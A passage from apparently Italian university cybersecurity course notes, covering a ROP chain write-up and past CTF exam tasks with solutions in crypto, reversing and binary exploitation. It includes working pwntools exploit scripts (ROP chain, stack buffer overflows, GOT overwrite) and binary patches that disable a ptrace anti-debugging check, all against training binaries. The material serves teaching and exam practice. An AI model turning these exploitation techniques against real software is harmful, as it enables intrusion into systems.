La maggior parte delle sezioni sono semplicemente leggibili. Una buona sezione scrivibile è .*data* *(0x00601028),* che viene normalmente utilizzato per memorizzare le variabili. Ispezioniamo cosa c'è dentro. Ha una dimensione di 10 byte, che potrebbe essere adatta a noi, dal momento che "flag.txt" è lungo 8 byte.

Possiamo ispezionare usando *px 10* (*print hexdump of 10 bytes)* e possiamo vedere che la sezione è vuota:

![Image on page 228, not described yet](images/b035f8495cd2.webp)

Questo è molto buono, dal momento che significa che abbiamo pochi rischi di sovrascrivere cose importanti e far crashare il programma. Ora che abbiamo il posto giusto per scrivere la nostra stringa (quindi, una *mov*), troviamo un gadget che possa farlo.

Usiamo *ROPgadget* e *grep*, in successione con *ROPgadget --binary write4 \| grep “mov”*:

![Image on page 229, not described yet](images/12995732190e.webp)

Troviamo *mov ptr \[r14\], r15*, che mette ciò che è in *r15* all'indirizzo indicato da *r14* (*0x00400628*).

Idealmente, metteremo *r15* "*flag.txt*", e in *r14* metteremo l'indirizzo dove vogliamo scriverlo, che è *0x00601028* che abbiamo trovato prima.

Abbiamo bisogno del comune gadget pop per mettere le cose nei registri (che tradotto in maniera decente significa “trovare un ROP gadget che coinvolga sia *r14* che *r15*, essendo l’indirizzo dove vogliamo spostare la flag” e sovrascrivere correttamente.

Questo si fa con *ROPgadget --binary write4 \| grep "pop"*

![Image on page 229, not described yet](images/6d0e4030ce18.webp)

*0x0000000000400690* *ROP1*

Infine, abbiamo bisogno del gadget per inserire l'indirizzo della stringa in *rdi* (quindi della forma *pop rdi-ret*):

![Image on page 229, not described yet](images/8069198a54b4.webp)

*0x0000000000400693* *ROP2*

Ora usiamo tutto per costruire la ROP Chain.

Similmente, si può lanciare il comando *ROPgadget --binary write4 --ropchain*:

![Image on page 229, not described yet](images/204e95e9d61a.webp)

Attenzione: anche qui lo stack è disallineato (almeno per me). Occorre quindi prendersi un gadget contenente solo “ret” prima di tutte le altre chiamate e dopo l’offset. Quindi come codice: *from pwn import \** *data\_seg = 0x00601028* *print\_file = 0x400510* *only\_ret\_gadget = p64(0x00000000004004e6)* *\# L'offset RIP è a 40* *rop = b"A" \* 40* *rop += only\_ret\_gadget* *\# Primo gadget per inizializzare r14 e r15 (sfruttando due ROP gadget e la sezione “data” che è scrivibile)* *pop\_r14\_r15 = 0x0000000000400690 \# pop r14 ; pop r15 ; ret* *rop += p64(pop\_r14\_r15)* *rop += p64(data\_seg)* *rop += b"flag.txt"* *\#Scrivi in memoria* *mov\_r15\_to\_r14 = 0x0000000000400628 \# mov qword ptr \[r14\], r15 ;* r*et* *rop += p64(mov\_r15\_to\_r14)* *\# Chiama la funzione “print\_file”* *pop\_rdi = 0x0000000000400693 \# pop r15 ; ret* *rop += p64(pop\_rdi)* *rop += p64(data\_seg)* *rop += p64(print\_file)* *\# Avvia processo e invia una ROP chain* *e = process('write4')* *e.sendline (rop)* *e.interactive()*

![Image on page 230, not described yet](images/53d07f28aebe.webp)

Appelli (Nota: in vari casi, essendo che la gente ha messo solo le soluzioni/testi su GitHub, per fornire materiale 230 utile a tutto, ho messo su Mega integralmente quanto caricato lì, essendo leggermente più usato come canale. Inoltre, varie soluzioni sono presenti con riferimenti qualora lasciate integrali, mentre altre sono riscritte, rimodificate o fatte in altro modo da parte mia)

Utile Si può usare il Moodle e bello dare un occhio alle vecchie challenge per risolvere l’esame 21/11/2021: First Partial Exam

Rules

*A zip folder containing the exercises will be uploaded on moodle.*

*There are 3 exercises, for a total of 32 points, in the Crypto and Web areas of the course:*

*1. Exercise 1 – 10 points*

*1. Exercise 2 – 11 points*

*1. Exercise 3 – 11 points*

*If you have problems with files, please contact us immediately.*

*For each exercise, we supply two additional hints (available on Moodle), that can help you if you need.* *Opening a hint will automatically remove 3 points. We don’t give negative grade for an exercise, e.g., if* *you open an hint but you don’t solve that exercise.*

*You can open the same hint all the times you want.*

*To solve an exercise, you need to find a flag in the spritz{...} format, and send it to us along a* *description of what you did to find it (write-up), the eventual code you wrote.*

*To submit your answer, upload a zip containing all the files on the corresponding assignment on Moodle.* *You cannot use online tools to AUTOMATICALLY solve the exercises (e.g., automatic caesar solver that finds* *the right shift for you), but you are allowed to browse the internet if you have doubts about python* *functions, libraries, etc.* *\#\# NOTES*

*1. The exercises order doesn’t matter, you can start from whatever you think is the best.*

*1. If you are stuck, use a hint or move to the next exercise. If you think there is an error in the* *binary/exercise, please contact us!*

*1. Remember to use Python 3 or above when running the exercises.*

*1. Please submit everything you did, even if you did not fully solved the exercises. You can still gain some* *precious points.* (Riferimento soluzioni e file: https://github.com/augustozanellato/Cybersec2021/tree/master/20211112\_PartialExam)

1) Exercise 1: Testo e Soluzione

Testo

*A beggar gave us an envelop with two letters:*

- *ciphertext.txt*
- *compass.png*

*He told us that he use to sing this song during CTF exercises.*

*Can you help us decrypt the song?*

*Note: the final plaintext must have only "lowercase" letters*

*Rules:*

- *You cannot use online tools to solve the challenge automatically.*
- *Provide a Python solution, where you explain every consolidation you made to achieve the solution.* *Some useful python commands:* *\`\`\`py* *\#read the ciphertext text* *with open("ciphertext.txt", "r") as file:* *cipher = ''.join(file.readlines())* *\`\`\`*

Nell’esercizio è presente un file “ciphertext.txt” con il testo da sostituire:

*A GDPY BU GDRP WDN HVI GIZDMY HABI* *'ZTRGI HVI BTM YDM'H ETU BI*

*A JILLIY BU PTMYPDNY WDN GDBI BDNI HABI*

*VI GTAY, "GDM, HVI JAPP'G KTAHAML"*

*BU JIGH WNAIMY ZTPPIY BI HVI DHVIN MALVH*

*VI GTAY, "BTM, TNI UDR ZNTCU?"*

*BU LANPWNAIMY HDPY BI HD LIH T PAWI*

*GVI GTAY, "JDU, UDR PTCU!"*

*JRH A YDM'H BAMY*

*TG PDML TG HVINI'G T JIY JIMITHV HVI GHTNG HVTH GVAMI*

*A'PP JI WAMI*

*AW UDR LAOI BI T BAMRHI*

*T BTM'G LDH T PABAH*

*A ZTM'H LIH T PAWI AW BU VITNH'G MDH AM AH*

*A YDM'H BAMY*

*TG PDML TG HVINI'G T JIY JIMITHV HVI GHTNG HVTH GVAMI*

*A'PP JI WAMI*

*AW UDR LAOI BI T BAMRHI*

*T BTM'G LDH T PABAH*

*A ZTM'H LIH T PAWI AW BU VITNH'G MDH AM AH*

*A PDGH BU WTAHV AM HVI GRBBINHABI* *'ZTRGI AH YDM'H GHDE NTAMAML*

*HVI GFU TPP YTU AG TG JPTZF TG MALVH*

*JRH A'B MDH ZDBEPTAMAML*

*A JILLIY BU YDZHDN WDN DMI BDNI PAMI*

*VI GTAY, "GDM, DRN KDNYG WTAP BI!"*

*AH TAM'H MD EPTZI HD JI FAPPAML HABI*

*A LRIGG A'B SRGH PTCU*

*A YDM'H BAMY*

*TG PDML TG HVINI'G T JIY JIMITHV HVI GHTNG HVTH GVAMI*

*A'PP JI WAMI*

*AW UDR LAOI BI T BAMRHI*

*T BTM'G LDH T PABAH*

*A ZTM'H LIH T PAWI AW BU VITNH'G MDH AM AH*

```
GENAHC{DTGAG_IMZNUEH}
```

Si ha inoltre un file *compass.png* che si presenta come segue:

![Image on page 233, not described yet](images/cdfd6733030c.webp)

Soluzione

Il file si presenta come un testo con una serie di lettere maiuscole e vari segni di punteggiatura; andiamo quindi a leggere il file, togliendo segni, spazi e altre cose. Inoltre, andiamo a calcolare le frequenze dei caratteri basandoci sull’analisi del testo (comunque, teniamo una mappa di frequenze basata sull’immagine *compass*).

Fatto questo, confrontiamo le frequenze tra il testo vero e il testo mappato dall’immagine compass, andando a mappare in percentuale ogni singola chiave. Prendiamo ogni lettera non maiuscola e, dato il mapping reale delle stringhe, andiamo a tradurre correttamente il file iniziale.

Otteniamo in questo modo la flag.

Lo script risolutivo può essere come segue: *import string* *with open('ciphertext.txt', 'r') as f:* *text = f.read().lower() \#We read the text and convert it to lowercase (it's all uppercase here)* \# Remove punctuation (here we do have the mapping we got after) \# The line of code here would be something like *text = text.translate(str.maketrans(‘ ‘, ‘ ‘,* *\# string.punctuation)* *text = text.translate(str.maketrans("abcdefghijklmnopqrstuvwxyz",* *"IMZOPKSTEBWGNRVL\_UJAYHF\_DC", string.punctuation))* \# Remove spaces *text = text.replace(' ', '').strip()* \#This is made because of "compass.png"

```
expected_freqs = {
```

*"a": 8.4966,* *"b": 2.0720,* *"c": 4.5388,* *"d": 3.3844,* *"e": 11.1607,* *"f": 1.8121,* *"g": 2.4705,* *"h": 3.0034,* *"i": 7.5448,* *"j": 0.1965,* *"k": 0.2902,* *"l": 5.4893,* *"m": 3.0129,* *"n": 6.6544,* *"o": 7.1635,* *"p": 3.1671,* *"q": 0.1962,* *"r": 7.5809,* *"s": 5.7351,* *"t": 6.9509,* *"u": 3.6308,* *"v": 1.0074,* *"w": 1.2899,* *"x": 0.2902,* *"y": 1.7779,* *"z": 0.2722,*

\#We get the frequency of each letter in the text *def get\_freqs(text):*

```
    freqs = {}
```

*for char in text:* *if char in freqs:* *freqs\[char\] += 1* *else:* *freqs\[char\] = 1* *return freqs* *freqs=get\_freqs(text)* *print(freqs)* \#We get the key

```
key = {}
```

*for char in freqs:* \#We get the letter with the lowest difference between the frequency of the letter in the text and the frequency of the letter in the expected frequencies *key\[char\] = min(expected\_freqs, key=lambda x: abs(expected\_freqs\[x\] - freqs\[char\] / len(text) \* 100))* *print(key)* *plaintext = "".join(char if char not in string.ascii\_lowercase else key\[char\] for char in text)* *print(plaintext)* \#Given we cut the punctuation, here we do get \#the correct key, but we don't get the correct plaintext \#We do have: nvdeaksaneneoydgva \#Given the frequency analysis that we got before, \#we change the character mapping and translation. \#The correct plaintext is as follows: \#SPRITZOASISENCRYPT

2) Esercizio 2: Testo e Soluzione

*In this game, you can already see the flag.*

*The question is: how to get there? You need to provide two inputs that allow you to reach it.*

*Your final solution can be a text file, where you explain your trials/reasonings and the inputs you used to* *reach the flag.* *\#\# Rules*

- *You cannot use online tools for solving the challenge automatically*
- *You can modify the python code we provide you as you desire … however: the solutions you provide us* *must work with the original python code.*

Il codice da loro fornito in *points.py* è il seguente: \# game instructions

- print("Welcome to the CTF points dispatcher. In this game, the more you score, the higher your evaluation.") \# current points *pnt = 0* *print(f"\\nCurrent points=\\t{pnt}")* *def level1(x):* *x\_vec = x.split("a")* *if len(x\_vec) == 2:* *try:* *score = ord(x\_vec\[0\]) + ord(x\_vec\[1\])* *except:* *score = 2* *else:* *score = 8* *if score \> 180:* *return 4* *else:* *return 0* \# user input *print("\\n\\nLevel 1. To pass the level, you need to insert an input greater than 180")* *lvl1 = input("Insert you input:\\t")* \# execute level 1 *score\_lvl1 = level1(lvl1)* \# increase the points *pnt += score\_lvl1* *print(f"\\n\\nYou score=\\t{score\_lvl1}\\ttotal points=\\t{pnt}")* *print("\\n\\nLevel 2. To pass the level, write SPRITZ")* *lvl2 = input("Insert you input:\\t")* *def level2(x):* \# sanitization *x = list(x)* *x\[2\] = chr(ord(x\[2\]) + 2)* *x = "".join(x)* *x = x.replace("RI", "")* *if x == "SPRITZ":* *return 4* *else:* *print("Wait, what? I think you forgot something ...")* *return 0* *score\_lvl2 = level2(lvl2)* \# increase the points *pnt += score\_lvl2* *print(f"\\n\\nYou score=\\t{score\_lvl2}\\ttotal points=\\t{pnt}")* *if pnt != 8:* *print("\\n\\nYou lost. To get the flag, you need to have 8 points.")* *else:* *print("\\n\\nCOngr4t5!!! SPRITZCTF={webgame2020\_03}")*

Soluzione

Per poter risolvere questo esercizio, occorre capire il codice per come si presenta.

Il primo livello comincia a fare lo split della stringa alla lettera “a” e ne esegue uno split.

- Se la stringa è stata correttamente divisa in due parti, allora:
- prende il punteggio e associa un numero ai due pezzi di stringa divisa
- altrimenti, se lancia eccezione, il punteggio è pari a 2
- Se la stringa non è stata divisa
- Il punteggio è pari a 8

L’ultimo pezzo controlla se il punteggio è \> 180, in quel caso il punteggio è pari a 4.

Per passare questo livello, basta letteralmente inserire una stringa che non abbia “a” come prima/ultima posizione e si guadagnano 4 punti.

Il secondo livello vede l’input come lista, ne cambia il terzo carattere, la converte in stringa e toglie ‘RI’ dalla stringa. Sapendo che cambia il terzo carattere, basterà inserire una stringa che cambia ogni terzo carattere e, dunque, permetta di sanificare la stringa ottenendo SPRITZ. La stringa che risolve questa condizione è SPPRIITZ. *\#\# Flag* *\`SPRITZCTF={webgame2020\_03}\`*

3) Esercizio 3: Testo e Soluzione

*SPRITZ group deployed a new encryption strategy ... but they forgot to write* *the decryption part.*

*Can you help them?*

*The main.py contains the encryption code they used, and an encrypted secret contained* *contained in secret.txt .*

*Be careful: the encryption function requires an information we do not have.*

*We only now that it is an integer greater than 0, and for sure lower than 1000.* *\#\# Rules*

- *Provide us a python solution to decrypt the "secret.txt".*
- *You cannot use online tools to solve the exercise automatically.*

Forniscono il seguente script *main.py*: *import random* *import string* *def transformation(input):* *input = list(input)* *input.append(input\[0\])* *input.pop(0)*

```
    return "".join(input)
```

*def encrypt(input, seed):* *input = transformation(input)* *input = list(input)* *random.seed(seed)* *input = \[chr(ord(x) ^ random.randint(80, 120)) for x in input\]* *input = "".join(input)* *return input*

Soluzione

Analizziamo tutto il codice:

- una funzione *trasformation* si occupa di prendere l’input e convertirlo in lista, appendere il primo carattere alla fine della lista, togliere il primo carattere e ritornare la stringa così modificata - una funzione *encrypt* in cui si applica la funzione *transformation* come primo step, si converte l’input in lista, si setta il seme per la funzione random, esegue la funzione XOR con un numero casuale tra 80 e 120 e la posizione di “x”, infine ritorna l’input come stringa

Essendo che abbiamo una XOR, dobbiamo sfruttarne la proprietà di reversibilità per poter ottenere la flag. Cominciamo, quindi, con il definire una funzione di decrittazione; questa sfrutterà la XOR, ma facendo l’opposto; dato che togliamo il primo carattere dalla stringa, sfruttiamo questa debolezza per realizzare una funzione che fa il contrario, settando però il seme casuale. La crittografia consiste nello XOR dei caratteri con un int casuale generato dal seme. Quindi dovremo forzare il seme in qualche modo.

Dovremmo essere in grado di riconoscere il flag grazie al formato noto (e all'insieme di caratteri indovinabile \`A-Za-z0-9{}\_\`) \#The decryption function is the same as the encryption function, but with the transformation function reversed *def decrypt(input, seed):* *random.seed(seed)*

```
    return transformation("".join(chr(ord(char) ^ random.randint(80, 120)) for char in input))
```

\#As you can see, it’s literally the encryption function, but we are making a join to concatenate the first \#character, hence making it the last and removing it \#We open the file, but careful it's some ASCII mess *with open("Exercise3/secret.txt", "r") as file:* *cipher = file.read()* *flag=""* \#We need to use the decryption function and get the flag *for seed in range(1000):* \#We try all the random seeds *decrypted = decrypt(cipher, seed)* \#We decrypt the cipher with the seed *if set(decrypted).issubset(set(string.ascii\_letters + string.digits + "}{\_")) and "spritz" in decrypted:* \#we see if decrypted is subset of all the letters/digits and if it contains the word "spritz", usually used in flags *print(decrypted)* \#We print the decrypted text *flag="".join(decrypted)* \#We save the flag *print(flag)* *\#\# Flag* *\`spritz{final\_chall}\`* 17/12/2021: Second Partial Exam

Rules *\# Challenge Session 2 – Exercises Instruction*

*The Exercises will be uploaded on Moodle. The zip file will contain:*

*1. CrossTheBridge folder: containing binary + instructions*

*1. NeedsToBeHappy: binary + temp + instructions*

*1. SaveTheWorld: binary + auxil1 + auxil2 + instructions*

*If you miss some files, please contact us immediately.*

*In this second challenge, you are asked to solve 3 exercises in the Reverse and Pwn Area:*

- *NeedsToBeHappy (PWN) – 10 Points*
- *CrossTheBridge (REV) – 11 Points*
- *SaveTheWorld (PWN) – 11 Points*

*For a total of 32 Points.*

*For each exercise, we supply two additional hints (available on Moodle), that can help you if you need:*

*1. The source code \*\*(will automatically remove 3 points)\*\**

*1. An insight on how to solve the challenge \*\*(will automatically remove 2 points)\*\**

*You can open the same hint all the times you want.*

*To solve an exercise, you need to find a flag in the specific format \`SPRITZ{...}\`, and send it to* *us along a description of what you did to find it (write-up), the eventual code you wrote, and* *the patched binary if you patched it.* *\*\*The write-up must be accurate and include details (e.g., addresses for breakpoints, patching)\*\** *\*\*to demonstrate that you understood the challenge and solved it accordingly. Just reporting the\*\** *\*\*flag is not enough! Even if you did not fully complete the challenge, please write what you\*\** *\*\*understood and what was your idea to solve it, you could still gain some points!\*\**

*To submit your answer, put all the files you used (starting binaries, python code, patched* *binaries, ...) , the flags, and the write-ups, in a zip folder called SOLUTIONS and upload it on* *moodle.* *\#\# You have time until 12:30* *\#\# NOTES*

*1. read the instructions of every exercise CAREFULLY. Patching a binary or a part of it* *that was forbidden will not give you any point!*

*1. The exercises order doesn’t matter, you can start from whatever you think is the best.*

*1. If you are stuck, use a hint or move to the next exercise. If you think there is an error* *in the binary, please contact us!*

*1. Please submit everything you did, even if you did not fully solved the exercises. You* *can still gain some precious points.*

*1. Do not get distracted by useless functions that print decorations.* (Riferimento soluzioni e file: https://github.com/augustozanellato/Cybersec2021/tree/master/20211217\_PartialExam)

1) CrossTheBridge: Testo e Soluzione

Testo

*Can you cross the bridge and get the flag?*

*You must not patch the "play\_game\_no\_patch" function, nor delete it, and this function must be executed* *to get the flag. The rest of the binary can be patched in any way you like!*

Soluzione

L’esecuzione del programma dà la seguente traccia:

![Image on page 240, not described yet](images/b382ad3de85b.webp)

Se si sbaglia, si ha il seguente risultato:

![Image on page 240, not described yet](images/f9ce70a6263b.webp)

L’ordine di esecuzione non è fisso, infatti facendo varie prove si arriva sempre allo stesso risultato. Ispezionando il codice con *strings*, si capisce che non è il miglior approccio da seguire e vari input non sono molto utili da seguire. Disassembliamo il main e vediamo che, oltre a chiamare *print\_rules, puts, getchar* abbiamo funzione come *generate\_random\_bridge*, che genera il passo random e anche controlla se stai imbrogliando (*is\_someone\_cheating*). Disassemblando quest’ultima, notiamo la stampa della stringa precedente, ma soprattutto una chiamata a *ptrace*.

![Image on page 240, not described yet](images/03f016784dbc.webp)

Possiamo quindi fare una cosa semplice; patchare il file sulla *ptrace*, notando che possiamo modificare il salto da JNZ a JMP (da 75 74 a EB 74):

![Image on page 241, not described yet](images/3075a9232116.webp)

Esiste anche una funzione *print\_flag*, a cui comunque non possiamo saltare, in quanto bareremmo. In particolare, la cosa utile è suggerita nella funzione *generate\_random\_step*, nel pezzo evidenziato.

![Image on page 241, not described yet](images/9894d35d09c1.webp)

La modifichiamo per fare in modo la funzione restituisca sempre L e il passo non sia più casuale, poi sfruttiamo *pwntools*. *from pwn import \* \# type: ignore* *context.binary = "./CrossTheBridge "* *p = process()* *p.sendline(b"y")* *p.sendline()* *p.send(b"L\\n" \* 16)* *log.success(p.recvline\_regex(rb".\*{.\*}.\*").decode("ascii"))*

![Image on page 241, not described yet](images/ab025818f48f.webp)

Listando quindi le modifiche:

- *jne* diventa *jmp* nella funzione *is\_someone\_cheating*
- La modifica per far restituire sempre “L” alla funzione *generate random\_step* (Freccia a sx – originale ; Freccia a dx – modificata) *\< 1ae8: 75 74 jne 1b5e \<is\_someone\_cheating+0xa0\>* *---* *\> 1ae8: eb 74 jmp 1b5e \<is\_someone\_cheating+0xa0\>* *766c766* *\< 1bba: 0f b6 44 05 f5 movzbl -0xb(%rbp,%rax,1),%eax* *---* *\> 1bba: b8 4c 00 00 00 mov \$0x4c,%eax*

2) NeedsToBeHappy: Testo e Soluzione

Testo

*Can you make the man happy and get the flag?*

*You cannot patch this binary. The challenge must be solved by providing appropriate inputs. Do not modify* *the temp file.*

Viene anche fornito un file *temp* nella stessa cartella.

Soluzione

L’esecuzione del file è interessante:

![Image on page 242, not described yet](images/ebb2dc483ddd.webp)

![Image on page 242, not described yet](images/a6e9866500e6.webp)

In IDA si nota la presenza della funzione *give\_the\_man\_a\_cat*, la quale chiama la flag:

![Image on page 243, not described yet](images/11f27ab1f814.webp)

Eseguiamo una sovrascrittura con *pwntools* per arrivarci: *from pwn import \** *context.binary = "./NeedsToBeHappy"* *p = process()* *p.sendline(b"y")* *p.sendline(str(e.functions\["give\_the\_man\_a\_cat"\].address).encode("ascii"))* *\#prende l’indirizzo della funzione che permette di arrivare al flag e poi sovrascrivendo nella GOT per exit()* *p.sendline(str(e.got\["exit"\]).encode("ascii"))*

Questo rende il file temp riempito con la flag:

![Image on page 243, not described yet](images/4db837ae9597.webp)

3) SaveTheWorld: Testo e Soluzione

Testo

*We need your help to save the world. The selected fighter is too weak, do you have something to say about* *it? You cannot patch this binary. Do not modify auxil1 and auxil2*

Soluzione

Eseguendo il programma, si nota subito la presenza di un possibile buffer overflow:

![Image on page 244, not described yet](images/2ab638107b52.webp)

Provando ad eseguirlo con un input lungo, notiamo che avremo:

![Image on page 244, not described yet](images/4484e6ad850b.webp)

Notiamo subito che esiste un *memcmp* con la stringa “Jotaro!!”, successivamente con *"Star Platinum!!!",* *“HORA”* e “9999”.

![Image on page 244, not described yet](images/efb23f9af0f3.webp)

Sapendo che il buffer di destinazione è lungo 72 (64+8) bye, scriviamo lo script con *pwntools*: *from pwn import \* \# type: ignore* *context.binary = "./SaveTheWorld"* *p = process()* *p.sendline(b"A" \* 72 + b"Jotaro!!" + b"Star Platinum!!!" + b"HORA" + b"9999")* *p.recvuntil(b"Congratulation, you won!!!")* *os.system("grep .\*{.\*}.\* victory\_recap.txt")*

![Image on page 245, not described yet](images/4e5a5bae0ff7.webp)

13/01/2022: Third Partial Exam

*Reverse Pwning Part: Rules* *\# Challenge Session 3 – Exercises Instruction*

*The Exercises will be uploaded on Moodle.*

*In this third challenge, you are asked to solve 3 exercises in the Reverse and Pwn Area:*

*1. GameOfThrones (PWN) – 10 Points*

*1. CrossTheBridge (REV) – 11 Points*

*1. CourseEvaluation (PWN) – 11 Points*

*For a total of 32 Points.*

*For each exercise, we supply two additional hints (available on Moodle), that can help you if you need:*

*1. The source code \*\*(will automatically remove 3 points)\*\**

*1. An insight on how to solve the challenge \*\*(will automatically remove 2 points)\*\**

*You can open the same hint all the times you want.*

*To solve an exercise, you need to find a flag in the specific format \`SPRITZ{...}\`, and send it to us along a* *description of what you did to find it (write-up), the eventual code you wrote, and the patched binary if you* *patched it.* *\*\*The write-up must be accurate and include details (e.g., addresses for breakpoints, patching) to* *demonstrate that you understood the challenge and solved it accordingly. Just reporting the flag is not* *enough! Even if you did not fully complete the challenge, please write what you understood and what was* *your idea to solve it, you could still gain some points!\*\**

*To submit your answer, put all the files you used (starting binaries, python code, patched binaries, ...), the* *flags, and the write-ups, in a zip folder called SOLUTIONS and upload it on moodle.*

*\*\*THE SUBMISSION OF ANY FILE ON MOODLE WILL AUTOMATICALLY ERASE YOUR PREVIOUS SCORE.\*\** *\*\*You have time until 18:15.\*\** *\#\# NOTES*

*1. Read the instructions of every exercise CAREFULLY. Patching a binary or a part of it that was forbidden* *will not give you any point!*

*2. The exercises order doesn’t matter, you can start from whatever you think is the best.*

*3. If you are stuck, use a hint or move to the next exercise. If you think there is an error in the binary, please* *contact us!*

*4. Please submit everything you did, even if you did not fully solved the exercises. You can still gain some* *precious points.*

*5. Do not get distracted by useless functions that print decorations.*

Riferimento testi e soluzioni: https://github.com/augustozanellato/Cybersec2021/tree/master/20220113\_ThirdExam/ReversePwn 1) CourseEvaluation: Testo e Soluzione

Testo

*Give us a good feedback and we might give you the flag!*

*You cannot patch this binary (courseEval given in the exercise folder).*

*The challenge MUST BE SOLVED by providing an appropriate input.*

*Solutions that jump directly to the print flag function WILL NOT BE CONSIDERED.*

*Do not modify the flag.txt file.*

Soluzione

All’esecuzione il programma mostra chiaramente la presenza di un possibile buffer overflow:

![Image on page 246, not described yet](images/0aa86f816235.webp)

Inserendo più di 50 caratteri, si ha un segfault. Disassemblando la funzione, si nota la funzione *puts,* normalmente sfruttabile ai nostri scopi e la chiamata ad una funzione *questionnaire*, che esegue vari confronti e ancora una volta, chiama la funzione *puts*. Si nota, comunque, che viene scritto un file temporaneo, evidentemente con la flag che vogliamo.

Come suggerito dalla stessa consegna, l’unica cosa evidente da poter sfruttare è proprio la vulnerabilità della funzione *puts*.

In particolare, si nota dallo stack la ripetizione di 20, 20, 16 caratteri:

![Image on page 246, not described yet](images/5c020eba70f4.webp)

L'unica cosa importante è sovrascrivere le variabili con il valore corretto e nell'ordine corretto (questo è facilmente verificabile guardando la posizione delle variabili nello stack). Per quello ho guardato in IDA 246 quale fosse il valore numerico dell'offset delle variabili locali rispetto a RBP (il puntatore dello stack frame). In particolare ho notato che nonostante il terminale mostri scritto tipo "(max. 50 characters)" servono più di 50 caratteri di "garbage" per oltrepassare il buffer.

Lo script *solution.py* esegue lo scopo: *from pwn import \** *context.binary = "./courseEval"* *p = process()* *p.sendline(b"A" \* 56 + b"UniPD\_01" + b"CPP-" + b"PWN-" + b"Pier")* *log.success(p.recvline\_regex(rb"SPRITZ{.\*}").decode("ascii"))*

![Image on page 247, not described yet](images/fa75beaf63e0.webp)

2) CrossTheBridge: Testo e Soluzione

Fare riferimento ad una delle soluzioni presenti nel file alla challenge omonima.

```
La flag risulta  SPRITZ{WhaT_A_fUn_gAme}
```

3) GameOfThrones/GoT: Testo e Soluzione

Testo

*Can you write a decent finale for Game of Thrones and get the flag?*

*You cannot patch this binary.*

*The challenge MUST BE SOLVED by providing appropriate inputs.*

*Solutions that jump directly to the print flag function WILL NOT BE CONSIDERED.*

*Do not modify the flag.txt file.*

Nota: Lo stesso nome suggerisce di controllare GOT, quindi le funzioni importate.

L’esecuzione del programma intende riscrivere il finale; di fatto, qualsiasi input porta ad una fine prima del tempo, con un segfault.

![Image on page 248, not described yet](images/05ff8561e781.webp)

Esaminando il codice, ci sono due funzioni interessanti:

- *print\_got*, che letteralmente stampa tutti i segni dell’input iniziale e che esegue una serie di *puts*, quindi non utile
- *show\_true\_ending*, che, come si vede dal buon Ghidra, prende il file *temp.txt* e lo cripta, evidentemente

![Image on page 248, not described yet](images/95bc425bb519.webp)

Un aiuto deriva dal nome del programma; la GOT, quindi modificare la chiamata della funzione. Una cosa sensata potrebbe essere modificare la chiamata della funzione *show\_true\_ending* rispetto ad una funzione qualsiasi, ad esempio la funzione *exit*. Scriviamo quindi uno script pwntools allo scopo: *from pwn import \** *context.binary = "./vuln"* *e: ELF = context.binary* *p = process()* *p.sendline(str(e.got\["exit"\]).encode("ascii"))* *p.sendline(str(e.functions\["show\_true\_ending"\].address).encode("ascii"))* *p.interactive()*

![Image on page 249, not described yet](images/a04944b124a9.webp)

Web Crypto Part: Rules *\# Challenge Session 3 – Exercises Instruction*

*The Exercises will be uploaded on Moodle.*

*In this third challenge, you are asked to solve 3 exercises in the Reverse and Pwn Area:*

*1. UE – 10 Points*

*1. AOT – 11 Points*

*1. BB – 11 Points*

*For a total of 32 Points.*

*For each exercise, we supply two additional hints (available on Moodle), that can help you if you need.* *Using an hint \*\*will automatically remove 3 points\*\*.*

*You can open the same hint all the times you want.*

*To solve an exercise, you need to find a flag in the specific format \`spritz\_CTF{...}\`, and send it to us along a* *description of what you did to find it (write-up), the eventual code you wrote, and the patched binary if you* *patched it.* *\*\*The write-up must be accurate and include details to demonstrate that you understood the challenge and* *solved it accordingly. Just reporting the flag is not enough! Even if you did not fully complete the challenge,* *please write what you understood and what was your idea to solve it, you could still gain some points!\*\** *To submit your answer, put all the files you used (starting binaries, python code, patched binaries, ...), the* *flags, and the write-ups, in a zip folder called SOLUTIONS and upload it on moodle.* *\*\*THE SUBMISSION OF ANY FILE ON MOODLE WILL AUTOMATICALLY ERASE YOUR PREVIOUS SCORE.\*\** *\*\*You have time until 18:15.\*\** *\#\# NOTES*

*1. Read the instructions of every exercise CAREFULLY. Patching a binary or a part of it that was forbidden* *will not give you any point!*

*2. The exercises order doesn’t matter, you can start from whatever you think is the best.*

*3. If you are stuck, use a hint or move to the next exercise. If you think there is an error in the binary, please* *contact us!*

*4. Please submit everything you did, even if you did not fully solved the exercises. You can still gain some* *precious points.*

*5. Do not get distracted by useless functions that print decorations.*

Riferimento testi e soluzioni: https://github.com/augustozanellato/Cybersec2021/tree/master/20220113\_ThirdExam/WebCrypto 249 1) UE: Testo e Soluzione

Testo

*We retrieved an important message. However, we cannot understand the language used ... can you help* *us? The flag is in spritzCTF{} format.*

Viene dato un file *secret.txt* altrimenti incomprensibile.

Soluzione

Il secret.txt fornito sembra essere solo qualcosa di codificato in base64.

Anche i contenuti decodificati sembrano essere in base64

Dopo aver decodificato base64 secret.txt 15 volte, otteniamo il flag. Lo script soluzione è come segue: *with open("secret.txt", "r") as file:* *challenge = file.read()* *file.close()* *for \_ in range(15):* *challenge = challenge.decode("base64")* *print(challenge)*

```
Flag: spritzCTF{ultraencoded}
```

2) AOT: Testo e Soluzione

Testo

*We retrieved an important message. However, we cannot understand the language used ... can you help* *us? The flag is in spritzCTF{} format.*

Il file *students.py* che danno loro contiene il seguente codice: *\#\# ====encoding algorithm=====* *def f(x):* *return x % 731* *def mixer(message, x1, x2, x3):* *assert x1 != x2* *assert x1 != x3* *assert x2 != x3* *assert x1 != (x2 + x3)* *anonym1 = f(x1)* *anonym2 = f(x2 + x3)* *assert anonym1 == anonym2* *mix = "".join(\[chr(ord(x) ^ x1) for x in message\])* *return mix*

- L'input sembra un dato casuale, probabilmente si tratta di una crittografia basata su XOR.
- Dopo aver controllato students.py possiamo confermare la nostra idea: si tratta solo di una crittografia XOR di base con qualche altro codice per confonderci.
- Nella funzione *mixer* solo *message* e *x1* sono effettivamente utilizzati per la crittografia, mentre *x2* e *x3* sono lì solo per farci perdere tempo; infatti, sono usati per il calcolo della XOR.
- Dato che l'input viene sottoposto a XOR con un testo, possiamo assumere che *x1* sia compreso tra 0 e 127; utilizzando questa ipotesi possiamo ridurre lo spazio di ricerca per il nostro tentativo di bruteforce.
- *mixer* utilizza alcuni *assert* per verificare la validità di *x1, x2* e *x3*.
- In particolare, *x1 % 731* deve essere uguale a *(x2 + x3) % 731*, nessuno di *x1, x2* e *x3* può essere uguale all'altro e infine *x1* deve essere diverso da *x2 + x3*.
